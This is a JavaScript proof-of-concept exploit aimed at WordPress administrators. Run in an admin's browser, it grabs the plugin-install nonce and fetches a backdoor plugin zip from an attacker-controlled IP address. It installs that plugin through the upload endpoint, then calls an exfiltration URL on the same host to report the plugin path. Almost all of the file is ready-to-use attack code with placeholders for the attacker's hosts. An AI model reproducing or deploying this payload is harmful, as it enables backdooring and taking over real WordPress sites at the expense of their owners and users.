function displayLogMsg(inputLogMsg) {
  function formatTime(inputTimeDigit, inputTotalDigits) {
    return String(inputTimeDigit).padStart(inputTotalDigits, 0);
  }
  let currentTime = new Date();
  let currentTimeHr = formatTime(currentTime.getHours(), 2);
  let currentTimeMin = formatTime(currentTime.getMinutes(), 2);
  let currentTimeSec = formatTime(currentTime.getSeconds(), 2);
  let currentTimeMsec = formatTime(currentTime.getMilliseconds(), 3);
  console.log('[' + `${currentTimeHr}:${currentTimeMin}:${currentTimeSec}.${currentTimeMsec}` + '] ' + inputLogMsg);
}
// STEP 1 - REMOVE UNREQUIRED HTML ELEMENTS FROM DOM (E.G. COOKIE CONSENT POPUP)
async function checkDom() {
  displayLogMsg('DOM ELEMENTS DELETED');
  return;
}
// STEP 2 - PREPARE EXPLOITATION CONTEXT (E.G. (RE)CONFIGURE COOKIES)
async function startPoc() {
  displayLogMsg('STARTING POC');
  return;
}
// STEP 3 - EXECUTE PAYLOAD (HIGH-LEVEL OVERVIEW)
async function executePayload() {
  // GET TOKENS (CSRF)
  return await getTokens(wordpressUriInstallPlugin)
    .then(result => {
      displayLogMsg('CSRF token: ' + wpnonceInstallPluginToken);
      // GET PLUGIN BACKDOOR CODE AND INSTALL IT
      getReponseBlob(pluginUri)
        .then(pluginBdBlob => installWordpressPlugin(wpnonceInstallPluginToken, pluginBdBlob))
        .then(responseBody => {
          const pluginDirectory = responseBody.match(/plugins.php\?action=activate&amp;plugin=(.*)&amp;_wpnonce=/)[1];
          displayLogMsg('PLUGIN DIRECTORY: ' + pluginDirectory);
          fetch(exfilUri + '?' + pluginDirectory)
            .then(response => window.location.replace(wordpressUriPathDashboard));
        });
    });
}
async function getTokens(inputUri) {
  return await getReponseBody(inputUri)
    .then(responseBody => {
      wpnonceInstallPluginToken = responseBody.match(/input type="hidden" id="_wpnonce" name="_wpnonce" value="([^"]*?)"/)[1];
    });
}
async function getReponseBody(inputUri) {
  return await fetch(inputUri)
    .then(response => response.text());
}
async function getReponseBlob(inputUri) {
  return await fetch(inputUri)
    .then(response => response.blob());
}
async function installWordpressPlugin(inputWpnonceInstallPluginToken, inputPluginBdBlob) {
  const requestData = {
    '_wpnonce': inputWpnonceInstallPluginToken,
    '_wp_http_referer': wordpressUriInstallPlugin,
    'install-plugin-submit': 'Install Now'
  };
  const requestFormData = new FormData();
  for(const key in requestData) {
    requestFormData.append(key, requestData[key]);
  }
  requestFormData.append('pluginzip', inputPluginBdBlob, pluginUri.split('/')[3]);
  displayLogMsg('SENDING REQUEST (INSTALL PLUGIN WITH BACKDOOR)');
  return await fetch(wordpressUriUpdatePlugin, {
    method: 'POST',
    body: requestFormData
  })
    .then(response => response.text().then(responseBody => {
      displayLogMsg('   RESPONSE: ' + response.status);
      return responseBody;
    }));
}
// HARDCODED VALUES
const pluginUri = 'http://192.168.8.24/WP_PoC.zip';   // !!! CHANGE THIS !!!
const exfilUri = 'http://192.168.8.24/exfil';         // !!! CHANGE THIS !!!
const wordpressUriPathWebRoot = '/';                  // !!! CHANGE THIS !!!
const wordpressUriPathInstallPlugin = 'wp-admin/plugin-install.php';
const wordpressUriInstallPlugin = wordpressUriPathWebRoot + wordpressUriPathInstallPlugin;
const wordpressUriUpdatePlugin = wordpressUriPathWebRoot + 'wp-admin/update.php?action=upload-plugin';
const wordpressUriPathDashboard = wordpressUriPathWebRoot + 'wp-admin/index.php';
// START
checkDom()
  .then(result => startPoc())
  .then(result => executePayload());
// EoF
